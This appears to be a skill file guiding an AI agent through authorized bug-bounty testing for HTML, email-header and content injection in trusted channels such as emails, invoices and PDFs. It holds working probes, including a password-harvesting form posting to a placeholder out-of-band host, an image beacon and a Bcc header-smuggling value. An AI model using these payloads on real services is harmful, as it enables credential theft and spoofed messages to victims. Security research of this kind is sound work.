---
name: html_and_email_injection
description: HTML injection where script cannot run but trust can — emails, invoices, packing slips, notifications, admin views, PDFs — plus email header/SMTP injection and content spoofing in trusted channels, escalated to credential theft or worse
---

# HTML, Email and Content Injection

HTML injection without script execution pays when it lands **in a channel the
victim trusts**: a transactional email from the real domain, an invoice, a
printed packing slip, an admin dashboard, a PDF the company generates. The
disclosed reports that paid turned injected markup into something concrete —
stolen saved passwords, a changed shipping address on a printed slip, a
convincing request from the real sender. A bare `<h1>` in a search page does
not pay.

## Attack surface

| Sink | Typical injection point |
|---|---|
| Transactional email (invites, share notifications, receipts, password reset) | your display name, organisation name, invite message, comment, product name |
| Generated documents (invoices, packing slips, reports, PDFs) | memo fields, addresses, email address, order notes |
| Admin and support views | profile fields, ticket text, email shown in confirmation dialogs |
| Push/desktop notifications, chat previews | file names, message titles |
| SMTP configuration fields (integrations, self-hosted settings) | host, username, password — newline injection into the mail or config stream |
| Email addresses themselves | `"<b>x</b>"@example.com`, `%0d%0a` in the address |

## Detection — probe and signal

| Probe | Vulnerable signal |
|---|---|
| `<b>bz</b><a href=https://example.org>bz</a>` in a field that is emailed | the received email renders bold text and a live link |
| `<img src=https://YOUR-OOB/i>` in the same field | your OOB server logs a fetch when the email/document is opened (shows rendering, reveals client IP/UA) |
| `<form action=https://YOUR-OOB><input name=u><input type=password name=p>` in a rendered view | browser password manager autofills the injected form (the Stripe memo pattern) |
| Field value with `%0d%0aBcc: you@yours` or a raw newline | extra header honoured: you receive a copy, or the subject/body changes |
| Newline in SMTP/config settings | a later setting is overridden (in one disclosed case, renderer arguments → RCE) |
| Markup in an address on a packing slip / PDF | layout control: hide the real address, add instructions |

Use your own accounts as both sender and recipient; send to addresses you control.
`YOUR-OOB` is an interactsh host (`interactsh-client -v`). Read what arrived with
`read_mail` (the research mailbox and its `+tag` aliases), and look at the raw
HTML part, not a rendered preview: the template may escape in the preview and
not in the sent mail.

## Proof standard

- The rendered result in the real channel: the received email (headers showing
  the genuine sender domain), the generated PDF, the admin view — screenshot
  plus the raw source.
- One concrete abuse demonstrated on your own accounts: autofilled credentials
  sent to your OOB host, a forged instruction on a document, an extra recipient.
- Note what was filtered (`<script>`, `<form>`?) — it shapes severity.

## Anti-patterns

- Reflected HTML on a page with no trust value ("I can add a heading").
- Sending crafted emails to real third parties.
- Calling it XSS when no script runs; say HTML injection and show the real abuse.
- Email spoofing of the domain via missing SPF/DMARC alone — out of scope almost everywhere.
